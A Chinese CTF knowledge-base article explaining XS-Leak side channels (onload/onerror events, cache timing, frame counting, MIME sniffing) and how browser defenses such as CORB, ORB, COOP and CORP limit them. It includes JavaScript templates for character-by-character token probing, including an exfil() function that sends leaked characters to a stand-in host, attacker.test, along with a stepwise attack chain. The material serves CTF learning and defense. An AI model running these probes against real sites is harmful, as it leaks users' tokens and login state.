---
title: CTF Web - XS-Leak：跨站侧信道与逐字符读取
categories:
  - web
topics:
  - XS-Leak
  - 跨站侧信道
  - frame counting
  - 缓存探测
  - CORB
  - ORB
signals:
  - XS-Leak
  - 侧信道
  - frame counting
  - 缓存
  - onload
load_when: 目标有跨站不可读的敏感状态（token、搜索结果、登录态），需要通过事件/计时/缓存差异逐字符推断。
---

# CTF Web - XS-Leak：跨站侧信道与逐字符读取

> **适用版本**: Chrome 130+/Firefox 131+/Safari 18+ 的 CORB/ORB、COOP/CORP、`performance.now` 精度（Chrome 100+ 为 100µs 级）
> **最后更新**: 2026-12-14
> **覆盖**: 事件型（onload/onerror）、计时型（cache probing、frame timing）、frame counting、CORB/ORB 与 COOP 缓解、Content-Type 嗅探、逐字符读取
> **参考**: xs-leaks wiki、Chrome 的 CORB/ORB 设计文档、PortSwigger 跨站泄漏研究
> **边界**: 本文只写「跨站推断」；跨站写操作见 `knowledge/web-csrf.md`，跨站读（CORS 反射 + credentials）见 `knowledge/web-cors-misconfig.md`。

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 目标页面存在「随查询变化」的资源加载或状态：搜索结果页、`/user?name=`、`/redirect?url=`、带 `id` 的详情页。
- 目标没有 CORS 头，但会加载攻击者可控的资源（图片、脚本、iframe），或用 `Content-Type` 区分错误页与正常页。
- 题目给 bot，且 bot 的访问结果不可直接读——只能靠 PoC 页面自己「观察到」某些差异并外带。
- 响应有 `X-Frame-Options` 缺失或 `frame-ancestors` 宽松，能 iframe 嵌入。

### 5 分钟检查清单

```bash
# 1. 目标能否被 iframe
curl -sk -D- https://target/ -o /dev/null | grep -i -E 'x-frame-options|content-security-policy'

# 2. 目标是否回显查询、是否有 404/200 差异
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' 'https://target/search?q=ctf'
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' 'https://target/search?q=zzzz'

# 3. 响应是否带 Cache-Control / ETag（缓存探测的前提）
curl -sk -D- 'https://target/private' -o /dev/null | grep -i -E 'cache-control|etag|last-modified'
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| 无 `X-Frame-Options`、无 `frame-ancestors` | 可 iframe，frame counting 与 onload 可用 |
| 有 `Cross-Origin-Opener-Policy: same-origin` | `window.opener` 被切断，但 iframe 仍可能可用 |
| `Cache-Control: no-store` | 缓存探测不可用，转计时或事件 |
| 正常/异常响应 `Content-Length` 差很多 | 可做长度/计时型探测 |
| `Content-Type: text/html` 错误页 vs `application/json` | MIME 嗅探型探测可用 |
| 有 `Access-Control-Allow-Origin: *` 但无 credentials | 只能读公开内容，敏感态需 XS-Leak |

## 核心知识点

### 1. XS-Leak 的三类可观测面

XS-Leak 的本质是：浏览器允许跨站**发起**请求，但禁止跨站**读取**响应。所以攻击者寻找的是「请求的副作用能被观察」的那些量。可观测面只有三类：

| 可观测面 | 观察什么 | 前提 | 精度 |
| --- | --- | --- | --- |
| 事件 | `onload`/`onerror` 是否触发、触发顺序 | 资源能被跨站加载 | 布尔（命中/未命中） |
| 计时 | 加载耗时、缓存命中/未命中的时间差 | `performance.now` 精度够、噪声可控 | 通常 1–10ms 分辨 |
| 计数/布局 | `window.length`、`frames.length`、滚动条、`scrollHeight` | 能嵌入 iframe | 整数/布尔 |
| 缓存 | `caches.match` 命中、`fetch` 计时 | 响应可缓存 | 布尔 |

判定的第一步是**确定哪个量对输入敏感**。把同一请求发两次（一次带正确前缀、一次带错误前缀），如果某个量在两次之间有稳定差异，它就是候选信道；差异不稳定就换信道，不要靠加大样本硬扛。

第二件事是**噪声评估**：同一个探测重复 20 次，看耗时分布。中位数差小于分布宽度的一半就无法逐字符读，必须换更稳的信道（事件型最稳，缓存型次之，纯计时最差）。

信道的可组合性是排错的关键。一个目标往往同时具备多种可观测面，正确做法是「先用最稳的信道确认存在性，再用它校准输入」：例如先用 `<img>` 的 `onload` 确认 `/search?q=a` 与 `/search?q=b` 返回不同资源类型，再用缓存计时读「结果页是否包含关键词」。反过来先上计时型，往往会被噪声带偏，把「都命中」误判成「都不命中」。

误差来源也要分清楚：网络抖动、CDN 边缘缓存、浏览器连接池复用、目标侧的异步渲染，四者叠加会让纯计时信道在真实站点上基本不可用。CTF 环境通常是本地单机，可以只考虑连接池与缓存两类；一旦题目跑在公网，优先事件型。

### 2. 事件型：onload/onerror 与资源探测

最古老也最稳的信道。原理：`<img>`/`<script>`/`<link>` 的加载成功与失败会触发不同事件，而某些端点的成功/失败取决于用户状态。

| 标签 | 成功事件 | 失败事件 | 跨站可用性 |
| --- | --- | --- | --- |
| `<img>` | `onload` | `onerror` | 可用，但受 CORB 影响小 |
| `<script>` | `onload` | `onerror` | 可用；响应必须是 JS MIME 才执行，但事件仍触发 |
| `<link rel=stylesheet>` | `onload` | `onerror` | 需 CORS 才能读 `cssRules`，但事件可用 |
| `<iframe>` | `onload` | `onerror`（少见） | 可用，受 X-Frame-Options 限制 |
| `<object>`/`<embed>` | `onload` | `onerror` | 可用，行为因类型而异 |

典型利用：目标有 `/api/user/avatar?name=X`，不存在返回 404、存在返回 200 图片。攻击页对每个候选字符构造一个 `<img src="...?name=prefix+ch">`，在 `onload` 时外带该字符即可逐字符读。要点是**并发与顺序**：同时发 36 个探测会互相干扰缓存与连接池，通常一次只测一个字符、每个字符内部并发。

CORB（Cross-Origin Read Blocking）与 ORB（Opaque Response Blocking）会拦掉「跨站读取响应体」，但**不改变事件语义**：被 CORB 拦掉的响应仍然算「加载成功」，`onload` 照样触发。所以事件型信道在现代浏览器上依然有效，这是它比计时型更耐用的原因。

事件型还有两个实现细节值得记。第一是**标签的加载语义差异**：`<img>` 只要拿到 `image/*` 就触发 `onload`，拿到其它类型触发 `onerror`；`<script>` 要求 MIME 是 JS 类（`text/javascript`、`application/javascript`）才**执行**，但事件仍按「是否成功取回」触发，所以可以用它区分「404」与「200 但类型不对」。第二是**预加载与缓存**：`<link rel=preload as=fetch>` 不会触发 `onload`，`fetch` 的 `no-cors` 模式也不会；用错标签会让所有探测都「失败」，看起来像目标不存在。

判别时先本地复现：起一个返回 `image/png` 和返回 `text/html` 的两个端点，确认四种标签的事件矩阵与上表一致，再套到目标上。矩阵一旦确认，剩下的就是找一个「成功/失败由敏感状态决定」的端点。

### 3. 计时型：缓存探测与 cache probing

缓存探测利用「命中缓存比未命中快」。前提是响应可缓存（有 `Cache-Control` 且非 `no-store`），且攻击页能发起同一 URL 的请求。

| 步骤 | 操作 | 观察 |
| --- | --- | --- |
| 1 | 用 `fetch(url, {mode:'no-cors'})` 触发一次加载 | 响应进缓存 |
| 2 | 立刻再 fetch 一次并计时 | 命中则明显更快（<5ms） |
| 3 | 用带不同查询的 URL 做对照 | 未命中则慢（20ms+） |

现代浏览器把这个时序噪声压得很低，但引入了新的限制：`performance.now()` 在跨源隔离下精度更高；普通页面精度被降到 100µs–1ms。CTF 环境通常在本地，噪声小，计时型仍然可用；真实环境要靠大量重复取中位数。

另一个变体是 `Cache API` 探测：如果响应带 `Cache-Control: public` 且攻击页与目标同源（子域），可以直接 `caches.match(url)` 判断是否命中。跨源时 `caches` 不可用，只能靠计时。

计时型的成败几乎全在**测量方法**上，给一套可复用的做法：

1. `fetch(url, {mode:'no-cors', cache:'force-cache'})` 强制走缓存，若命中则几乎立即返回；再发一次 `cache:'reload'` 做「未命中」对照。
2. 每组测 15–20 次，取**中位数**而不是平均值（平均值会被首次 DNS/TLS 拖高）。
3. 用 `performance.now()` 记录，不要用 `Date.now()`（1ms 粒度不够）。
4. 两次测量之间 `await new Promise(r => setTimeout(r, 30))`，避免连接池复用带来的串行化误差。
5. 判定阈值用「命中组中位数 + 3×MAD」而不是拍脑袋的 5ms。

如果命中与未命中的差值只有 2–3ms，而抖动有 5ms，这条信道就废了，转事件型或 frame counting。CTF 里常见的「目标在本地 docker，响应 1ms」属于最好情况；公网目标别指望计时。

还有一条常被忽视的前提：**缓存键必须包含攻击者可控的部分**。如果目标对所有用户返回同一份静态资源，命中与否与敏感状态无关；只有当缓存键里包含用户输入（`?q=`、`?id=`）时，探测才有意义。

### 4. Frame counting 与布局型信道

`window.length` 返回页面内 iframe 的数量，跨源可读。如果目标页面的 iframe 数量取决于用户状态（例如「有未读消息时嵌入一个统计 iframe」），就能用 `window.length` 读出布尔值。

| 信道 | 读取方式 | 限制 |
| --- | --- | --- |
| `window.length` | `iframe.contentWindow.length` | 需要目标页面有可变数量的子 frame |
| `frames.length` | 同上 | 同上 |
| 滚动条 | 设置 iframe 宽度极小，观察 `scrollWidth` 是否溢出 | 跨源读不到 `scrollWidth`，只能用 `onresize`/`scroll` 事件间接判断 |
| `:target` 伪类 | `iframe.src="#fragment"` 后观察是否滚动 | 需要目标有对应锚点 |
| `window.name` | 目标页写 `window.name` | 需要目标配合 |

frame counting 在 CTF 里常见于「搜索结果页：命中时嵌入广告 iframe，未命中时不嵌」。判定方法：把 iframe 宽度设为 0 或 1px 不影响 `length`，只要页面加载完成即可读。

布局型信道（滚动条、`scrollHeight`）在现代浏览器里被跨源隔离削弱得厉害：跨源 iframe 的 `scrollHeight` 不可读，只能通过「是否出现滚动条」影响父页面的 `resize` 事件间接判断，噪声大、成功率低，通常作为最后手段。

frame counting 的实操要点：

```javascript
const f = document.createElement('iframe');
f.src = 'https://target/search?q=' + encodeURIComponent(prefix + ch);
f.onload = () => {
  exfil(prefix + ch + ':' + f.contentWindow.length);
};
document.body.appendChild(f);
```

三个坑：第一，`contentWindow.length` 在 `onload` 之前读会得到 0，必须等事件；第二，目标若有 `X-Frame-Options: SAMEORIGIN`，iframe 加载失败，`onload` 仍会触发（错误页），但 `length` 为 0，需要与「正常页面恰好 0 个 iframe」区分——做法是先用一个必然存在的锚点校准；第三，`sandbox` 属性会切断 `contentWindow` 访问，别给 iframe 加。

`window.name` 信道是 frame counting 的变体：如果目标页面把状态写进 `window.name`（老应用常见），攻击页在同一 iframe 上先用 `name` 读，再导航到同源空页读——但跨源时只能读到「导航前后 name 是否变化」，精度有限。现代浏览器对 `window.name` 的跨源清理更严格，成功率已明显下降。

判定这类信道是否可用的最快方式：本地起两个页面，一个含 0 个 iframe、一个含 1 个，确认你的读法能稳定区分，再套目标。

### 5. CORB、ORB、COOP 与 CORP 的缓解边界

这四个头/机制决定了哪些信道还能用：

| 机制 | 作用 | 对 XS-Leak 的影响 |
| --- | --- | --- |
| CORB | 拦掉跨站「非 HTML/JSON」响应的读取 | 事件型不受影响；计时型仍可用 |
| ORB | CORB 的后继，按 MIME 与内容嗅探决定是否给 opaque 响应 | 同上，事件仍触发 |
| CORP（`Cross-Origin-Resource-Policy`） | 响应声明只允许同源/同站加载 | `same-origin` 时 `no-cors` 请求直接失败，事件型变 `onerror` |
| COOP（`Cross-Origin-Opener-Policy`） | 切断 `window.opener` 引用 | 弹窗型探测失效，iframe 型不受影响 |
| COEP（`Cross-Origin-Embedder-Policy`） | 要求所有子资源带 CORP | 嵌入失败，frame counting 失效 |
| `X-Frame-Options`/`frame-ancestors` | 禁止 iframe | frame counting 与 iframe onload 失效 |

关键判断是 **CORP 与 XFO 是否覆盖了你要嵌的目标**。很多站点只给 API 加了 `XFO`，页面本身没加；或者只对静态资源加了 CORP，HTML 没加。逐个资源类型确认，不要用「站点有 CSP」推断「所有信道都死了」。

COOP 的细节值得单独记：`same-origin` 会让 `window.open` 打开的页面拿不到 `opener`，但**iframe 内的 `window.top`/`parent` 仍可访问自身**；攻击页读不到 iframe 内部，但仍能读 `iframe.contentWindow.length`（frame counting）与监听 `onload`。所以 COOP 不是 XS-Leak 的终结者，它只终结「弹窗 + opener 引用」那一类。

再补一组判据，用来快速判断「还能不能用」：

| 探测 | 先看什么 | 看到什么就该放弃 |
| --- | --- | --- |
| iframe onload | `X-Frame-Options`、`frame-ancestors` | 两者任一为 `DENY`/`none` |
| frame counting | 同上 + `sandbox` | 目标页面本身 0 iframe 且状态不影响数量 |
| 资源事件 | `Cross-Origin-Resource-Policy` | `same-origin` 且目标确实设置了 |
| 计时/缓存 | `Cache-Control` | `no-store` 或 `private, max-age=0` |
| 弹窗 opener | `Cross-Origin-Opener-Policy` | `same-origin`（且无 iframe 替代信道） |

注意这些头通常是**按路由**设置的，不是全站统一。CTF 里常见「登录页有无 XFO、后台页没有」，或者「API 有 CORP、HTML 没有」。所以要在真正承载敏感状态的 URL 上测，而不是在首页测。

`Sec-Fetch-Site` 也值得看一眼：现代浏览器会带 `cross-site`/`same-site`/`same-origin`/`none`，部分服务端据此拒绝跨站请求。如果目标校验它，XS-Leak 的「发起」这一步就会被拦在服务端，所有信道一起失效——这时只能走同站子域。

### 6. Content-Type 嗅探与错误页侧信道

浏览器对跨站资源的处理取决于 `Content-Type` 与内容嗅探（MIME sniffing）。这带来一类信道：**同一 URL 在不同状态下返回不同 MIME**，攻击者用不同标签加载，观察哪个标签成功。

| 返回类型 | `<img>` | `<script>` | `<link>` | `<iframe>` |
| --- | --- | --- | --- | --- |
| `image/png` | onload | error | error | onload |
| `text/html` | error | onload（若被当 JS 解析则可能报错） | error | onload |
| `application/json` | error | onload（JSON 是合法 JS 表达式） | error | onload |
| `text/plain` | error | onload（可能语法错误） | error | onload |
| `application/octet-stream` | 下载，不触发 | error | error | onload |

典型利用：登录后访问 `/admin` 返回 200 HTML，未登录返回 302 到登录页（也是 HTML）——两者 MIME 相同，事件型无法区分；但如果未登录返回 `application/json` 错误，就能用 `<img>` 的 onload/onerror 区分登录态。

还有一个更细的信道是 **重定向差异**：`<img>` 跟随 302 后最终资源类型决定事件。目标在「有权限」时 302 到图片、无权限时 302 到 HTML，就能用 `<img>` 区分。判定时用 `curl -I -L` 看最终 `Content-Type`，再决定用哪个标签。

这一节也是与 CORS 的分界：CORS 需要响应带 `Access-Control-Allow-Origin` 才能**读内容**；XS-Leak 只需要**观察到副作用**。当 CORS 完全关闭时，XS-Leak 是唯一出路。

`X-Content-Type-Options: nosniff` 会改变上表：带 `nosniff` 时，`<script>` 不再接受非 JS MIME，`<img>` 不再嗅探 HTML，事件矩阵更「干净」，反而更容易判定——只要目标带 `nosniff`，事件型信道就变成严格的「MIME 匹配 / 不匹配」两态。

另一条常被忽视的差异是**错误页的 Content-Length**。同一状态码下，`size_download` 差几百字节也能作为布尔信道：攻击页用 `<img>` 加载时无法读长度，但可以用「加载耗时与是否在 100ms 内完成」近似；更稳的是用 `fetch` 的 `no-cors` 拿 opaque 响应——虽然读不到 body，但 `response.type === 'opaque'` 且能通过 `Content-Length` 不可读，只能退化为计时。

结论：MIME 型信道的精度取决于 `nosniff` 与响应类型的一致性。先 `curl -I` 把「成功/失败」两种状态的 `Content-Type` 与 `Content-Length` 列成表，再从表里挑一列差异最大的，映射到能区分的标签。

## 攻击链与解题流程

### Step 1：确认可观测面

**前置条件**：目标 URL 与 bot；知道要推断的敏感状态（登录态、token 字符、搜索结果是否存在）。

**命令**：

```bash
# 看能否 iframe、是否可缓存
curl -sk -D- https://target/ -o /dev/null | grep -i -E 'x-frame-options|content-security-policy|cache-control|etag'
# 看状态差异
curl -sk -o /dev/null -w 'code=%{http_code} type=%{content_type} size=%{size_download}\n' https://target/private
curl -sk -o /dev/null -w 'code=%{http_code} type=%{content_type} size=%{size_download}\n' https://target/public
```

**预期输出**：找到至少一个在「有状态/无状态」之间变化的量（状态码、`Content-Type`、`size_download`、可缓存性）。没有差异就不能做 XS-Leak，先去确认目标是否真的按状态返回不同响应。

**失败分支**：

- 现象：两者完全一致 → 原因：服务端不按状态区分响应 → 下一步：改找「带用户输入的搜索/重定向」端点。
- 现象：所有响应都 `no-store` → 原因：禁缓存 → 下一步：放弃缓存探测，用事件或计时。

### Step 2：选信道并做噪声基线

**前置条件**：已知差异量；有一台能跑浏览器的机器（Playwright/Puppeteer）。

**命令**：

```javascript
// 在攻击页里对同一 URL 连续计时，评估噪声
const t = [];
for (let i = 0; i < 20; i++) {
  const s = performance.now();
  await fetch(url, {mode: 'no-cors', cache: 'reload'});
  t.push(performance.now() - s);
}
console.log(t.sort((a,b)=>a-b));
```

**预期输出**：打印 20 个耗时，中位数与分布宽度。若「命中/未命中」两组分布不重叠，计时可用；重叠则换事件型。

**失败分支**：

- 现象：耗时全在 1ms 内且无差异 → 原因：`no-cors` fetch 走的是不同缓存路径 → 下一步：改用 `<img>`/`<script>` 标签加载并监听事件。
- 现象：噪声极大 → 原因：网络抖动 → 下一步：改在本地起服务、或改用缓存 API（同源子域时）。

### Step 3：构造逐字符探测

**前置条件**：信道稳定；知道敏感串的字符集（`[a-z0-9_-]` 或十六进制）。

**命令**：

```html
<script>
const CHARS = 'abcdefghijklmnopqrstuvwxyz0123456789';
let prefix = '';
function probe(ch, done) {
  const img = new Image();
  const url = `https://target/api/check?token=${encodeURIComponent(prefix + ch)}`;
  img.onload = () => done(ch, true);
  img.onerror = () => done(ch, false);
  img.src = url;
}
</script>
```

**预期输出**：某个字符触发 `onload`（或 `onerror`），其余不触发；把该字符追加到 `prefix` 后重跑，直到拼出完整串或遇到终止符。

**失败分支**：

- 现象：所有字符都触发同一事件 → 原因：端点对任意输入都返回 200 → 下一步：找一个真正「前缀匹配才成功」的端点。
- 现象：结果随机 → 原因：并发干扰缓存 → 下一步：串行化，每个字符之间加 50–100ms 间隔。

### Step 4：外带结果并控制节奏

**前置条件**：探测可用；bot 有访问日志或能回连攻击者服务器。

**命令**：

```javascript
// 只外带命中的字符，避免请求过多
function exfil(ch) {
  new Image().src = `https://attacker.test/log?c=${encodeURIComponent(ch)}`;
}
```

**预期输出**：攻击者服务器日志按顺序出现字符，拼起来就是敏感串。若日志为空，说明探测没命中或外带被 CSP 拦。

**失败分支**：

- 现象：外带请求被 CSP 拦 → 原因：`connect-src`/`img-src` 限制 → 下一步：改用 `location` 跳转或 DNS 外带（若允许）。
- 现象：字符顺序错乱 → 原因：并发导致外带乱序 → 下一步：串行 + 在 URL 中带序号。

### Step 5：验证与收敛

**前置条件**：已读出候选串；需要在真实目标上确认。

**命令**：

```bash
# 用读出的串直接验证
curl -sk -H "Cookie: session=$SESSION" "https://target/api/check?token=$CANDIDATE" -D- -o /dev/null
```

**预期输出**：返回 200 或与「正确」状态一致，说明读出的串有效；若返回 404/403，说明中途有字符读错，回 Step 3 换信道重读该位。

**失败分支**：

- 现象：前缀正确但整体校验失败 → 原因：串里有非法字符或长度不同 → 下一步：扩大字符集、加入长度探测（先读长度再读内容）。
- 现象：每次读出的结果不同 → 原因：目标状态在变（会话过期、bot 重登）→ 下一步：缩短单次会话时长，或先固定会话再读。

## 常见变体与绕过

- **`onload`/`onerror` 布尔探测**：最稳，适合「存在/不存在」。
- **缓存计时**：适合「是否已缓存」，需要可缓存响应。
- **frame counting**：适合目标页面 iframe 数量随状态变化。
- **`window.length` 逐字符**：把每个候选字符映射成不同 iframe 数。
- **Content-Type 嗅探**：用不同标签区分响应类型。
- **重定向链差异**：最终 URL 的 MIME/大小随状态变化。
- **`window.name` 信道**：目标页写入 `window.name` 后可跨源读。
- **`:target` 伪类 + 锚点**：判断页面是否有某个 `id`。
- **SVG/字体加载差异**：用 `@font-face` 的 `unicode-range` 判断字符存在。
- **`performance.getEntriesByType('resource')`**：同源可用，跨源只剩时序。
- **Error 事件的消息差异**：部分浏览器在 `window.onerror` 里泄露跨源脚本错误类型。
- **COOP 绕过**：用 iframe 替代弹窗，继续 frame counting。

## 工具与脚本模板

- **xs-leaks wiki**：信道分类与浏览器兼容表。
- **Playwright**：最可靠的 PoC 验证环境（可控浏览器版本）。
- **Puppeteer**：同上，适合 Node 生态。
- **Burp Collaborator**：接收外带请求。
- **`http-server`/`ngrok`**：托管攻击页并暴露到公网。
- **Chrome DevTools Performance**：分析缓存命中与耗时。
- **`curl --write-out`**：快速比对状态码/类型/大小。
- **`ffuf`**：枚举会随状态变化的端点。
- **`interactsh`**：DNS/HTTP 外带。
- **自写 Python**：见下，批量差分响应。

```python
#!/usr/bin/env python3
"""只读差分：对比同一端点在两种输入下的响应元数据，寻找 XS-Leak 信道。"""
import sys, urllib.request

def meta(url: str) -> tuple:
    req = urllib.request.Request(url, headers={"User-Agent": "xsleak-probe"})
    try:
        with urllib.request.urlopen(req, timeout=8) as r:
            body = r.read(4096)
            return r.status, r.headers.get("Content-Type"), len(body), r.headers.get("Cache-Control")
    except Exception as e:  # noqa: BLE001
        return getattr(e, "code", "ERR"), None, 0, None

def diff(base: str, a: str, b: str) -> None:
    for label, q in (("A", a), ("B", b)):
        print(label, meta(f"{base}?{q}"))

if __name__ == "__main__":
    diff(sys.argv[1], sys.argv[2], sys.argv[3])
```

## 易错点与验证

| 易错点 | 现象 | 修正 |
| --- | --- | --- |
| 用 curl 判断浏览器行为 | curl 不执行 JS、不遵守 CORB | 用 Playwright 验证 |
| 把「响应可读」当「XB-Leak 可用」 | 实际有 CORS 就直接读了 | 先确认 ACAO 是否带 credentials |
| 忽略缓存键 | 探测命中别人的缓存 | 每个探测 URL 加随机参数 |
| 计时样本太少 | 结论随机 | ≥20 次取中位数，看分布 |
| 并发探测 | 结果互相污染 | 串行 + 间隔 |
| 忘记 bot 的浏览器版本 | 本地能打、目标不能 | 用题目给出的版本 |
| 把 302 当失败 | 重定向后资源才是关键 | `curl -L` 看最终类型 |
| COOP 误判 | 以为弹窗不可用就全废 | iframe 信道仍可能可用 |
| 外带被 CSP 拦 | 日志为空 | 换 `location`/DNS 信道 |

## 进阶方向

- 与 CSRF 串联：先 XS-Leak 读 token，再 CSRF 改状态（`knowledge/web-csrf.md`）。
- 缓存投毒 + XS-Leak：把探测结果写进缓存再读（`knowledge/web-cache-poisoning.md`）。
- 跨源隔离（COOP+COEP）下的新信道研究。
- 字体/`unicode-range` 逐字符读取。
- 浏览器指纹与版本相关的信道可用性矩阵。

## 参考来源

- [xs-leaks wiki](https://xsleaks.dev/) — 访问于 2026-12-14
- [PortSwigger - Cross-site leaks](https://portswigger.net/research/xs-leaks) — 访问于 2026-12-14
- [Chrome - CORB explainer](https://www.chromium.org/Home/chromium-security/corb-for-developers/) — 访问于 2026-12-14
- [Chrome - Opaque Response Blocking](https://chromium.googlesource.com/chromium/src/+/main/services/network/orb/README.md) — 访问于 2026-12-14
- [MDN - Cross-Origin-Opener-Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Cross-Origin-Opener-Policy) — 访问于 2026-12-14
- [MDN - Cross-Origin-Resource-Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Cross-Origin-Resource-Policy) — 访问于 2026-12-14
- [RFC 6265bis - Cookies](https://datatracker.ietf.org/doc/draft-ietf-httpbis-rfc6265bis/) — 访问于 2026-12-14
- [web.dev - COOP/COEP](https://web.dev/articles/why-coop-coep) — 访问于 2026-12-14
